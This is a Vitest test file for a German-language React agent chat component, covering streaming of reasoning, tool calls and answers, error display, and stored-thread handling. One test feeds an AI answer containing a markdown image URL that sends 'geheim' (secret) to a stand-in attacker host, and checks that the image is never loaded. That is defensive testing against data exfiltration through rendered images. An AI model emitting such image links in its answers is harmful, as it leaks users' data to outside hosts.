// id: ADR-0007
import { afterEach, describe, expect, it, vi } from "vitest";
import {
  cleanup,
  fireEvent,
  render,
  screen,
  waitFor,
} from "@testing-library/react";

/**
 * `AgentChat` turns the agent stream into one answer. Tokens before the first
 * tool call are reasoning; tokens after it are the answer. Without a tool
 * call the reasoning becomes the answer. An error event shows „Fehler: …“.
 * A stored thread is offered as „Fortsetzen“ or „Neu starten“.
 */

type StreamEvent = {
  type: string;
  content?: string;
  tool?: string;
  input?: Record<string, unknown>;
  output?: string;
  message?: string;
};

// The mock sends all events of a turn in one call, as `streamAgent` does
// when they arrive in one network chunk.
const script = vi.hoisted(() => ({ events: [] as StreamEvent[] }));

vi.mock("../../core/lib/api.ts", async (importOriginal) => ({
  ...(await importOriginal<typeof import("../../core/lib/api.ts")>()),
  streamAgent: (_body: unknown, onEvent: (e: StreamEvent) => void) => {
    for (const e of script.events) onEvent(e);
    return () => {};
  },
}));

const { AgentChat } = await import("./AgentChat.tsx");

afterEach(() => {
  cleanup();
  script.events = [];
  vi.unstubAllGlobals();
});

function ask(text: string) {
  fireEvent.change(screen.getByLabelText("Nachricht"), {
    target: { value: text },
  });
  fireEvent.click(screen.getByLabelText("Nachricht senden"));
}

function stubThread(exists: boolean): string[] {
  const calls: string[] = [];
  vi.stubGlobal(
    "fetch",
    vi.fn(async (input: RequestInfo | URL, init?: RequestInit) => {
      calls.push(`${init?.method ?? "GET"} ${String(input)}`);
      return {
        ok: true,
        status: 200,
        headers: { get: () => "application/json" },
        json: async () => ({ exists, ok: true }),
      } as unknown as Response;
    }),
  );
  return calls;
}

describe("AgentChat stream", () => {
  it("shows the tool call and the answer after it, and keeps the earlier tokens as reasoning (ORGME-AGENT-PHASE-RACE)", async () => {
    script.events = [
      { type: "token", content: "Ich schaue nach." },
      { type: "tool_start", tool: "list_todos", input: { status: "open" } },
      { type: "tool_end", tool: "list_todos", output: "2 Aufgaben" },
      { type: "token", content: "Du hast 2 offene Aufgaben." },
      { type: "done" },
    ];
    const { container } = render(<AgentChat />);
    ask("Was ist offen?");
    expect(await screen.findByText("Du hast 2 offene Aufgaben.")).toBeTruthy();
    const answer = container.querySelector(".agt-msg-col--asst .agt-bubble");
    expect(answer?.textContent).toBe("Du hast 2 offene Aufgaben.");
    const reasoning = container.querySelector(".agt-collapse");
    expect(reasoning?.textContent).toContain("Ich schaue nach.");
    const tool = container.querySelector(".agt-collapse--tool");
    expect(tool?.textContent).toContain("list_todos");
    expect(tool?.textContent).toContain("2 Aufgaben");
  });

  it("makes the tokens the answer when no tool was called", async () => {
    script.events = [
      { type: "token", content: "Guten " },
      { type: "token", content: "Morgen." },
      { type: "done" },
    ];
    render(<AgentChat />);
    ask("Hallo");
    expect(await screen.findByText("Guten Morgen.")).toBeTruthy();
    expect(screen.queryByText("Überlegung")).toBeNull();
  });

  it("shows an image of an answer as text and loads nothing", async () => {
    script.events = [
      {
        type: "token",
        content: "Hier: ![Grafik](https://evil.example/p?d=geheim)",
      },
      { type: "done" },
    ];
    const { container } = render(<AgentChat />);
    ask("Zeig es");
    expect(await screen.findByText("[Bild: Grafik]")).toBeTruthy();
    expect(container.querySelector("img")).toBeNull();
  });

  it("never makes a thinking block the answer", async () => {
    script.events = [
      { type: "thinking", content: "Interne Überlegung" },
      { type: "token", content: "Antwort" },
      { type: "done" },
    ];
    const { container } = render(<AgentChat />);
    ask("Frage");
    expect(await screen.findByText("Antwort")).toBeTruthy();
    expect(screen.getByText("Überlegung")).toBeTruthy();
    const answer = container.querySelector(".agt-msg-col--asst .agt-bubble");
    expect(answer?.textContent).toBe("Antwort");
  });

  it("shows „Fehler:“ and the message when the stream fails, then accepts a new message", async () => {
    script.events = [{ type: "error", message: "Modell nicht erreichbar" }];
    render(<AgentChat />);
    ask("Hallo");
    expect(
      await screen.findByText("Fehler: Modell nicht erreichbar"),
    ).toBeTruthy();
    expect(
      (screen.getByLabelText("Nachricht") as HTMLTextAreaElement).disabled,
    ).toBe(false);
  });

  it("offers „In Notiz übernehmen“ and passes the whole answer", async () => {
    script.events = [
      { type: "token", content: "Neuer Text" },
      { type: "done" },
    ];
    const apply = vi.fn();
    render(<AgentChat onApplyContent={apply} />);
    ask("Schreib das neu");
    fireEvent.click(await screen.findByText(/In Notiz übernehmen/));
    expect(apply).toHaveBeenCalledWith("Neuer Text");
  });
});

describe("AgentChat stored thread", () => {
  it("blocks the input until the user picks „Fortsetzen“, and deletes nothing", async () => {
    const calls = stubThread(true);
    render(<AgentChat entryId="e1" />);
    expect(
      await screen.findByText(
        "Für diesen Eintrag gibt es bereits ein Agenten-Gespräch.",
      ),
    ).toBeTruthy();
    expect(
      (screen.getByLabelText("Nachricht") as HTMLTextAreaElement).disabled,
    ).toBe(true);
    fireEvent.click(screen.getByRole("button", { name: "Fortsetzen" }));
    expect(
      (screen.getByLabelText("Nachricht") as HTMLTextAreaElement).disabled,
    ).toBe(false);
    expect(calls).toEqual(["GET /api/ai/agent/thread/e1"]);
  });

  it("deletes the stored thread with „Neu starten“", async () => {
    const calls = stubThread(true);
    render(<AgentChat threadId="assistant" />);
    expect(
      await screen.findByText(
        "Es gibt bereits ein Gespräch mit dem Assistenten.",
      ),
    ).toBeTruthy();
    fireEvent.click(screen.getByRole("button", { name: "Neu starten" }));
    await waitFor(() =>
      expect(
        (screen.getByLabelText("Nachricht") as HTMLTextAreaElement).disabled,
      ).toBe(false),
    );
    expect(calls).toContain("DELETE /api/ai/agent/thread/assistant");
  });
});
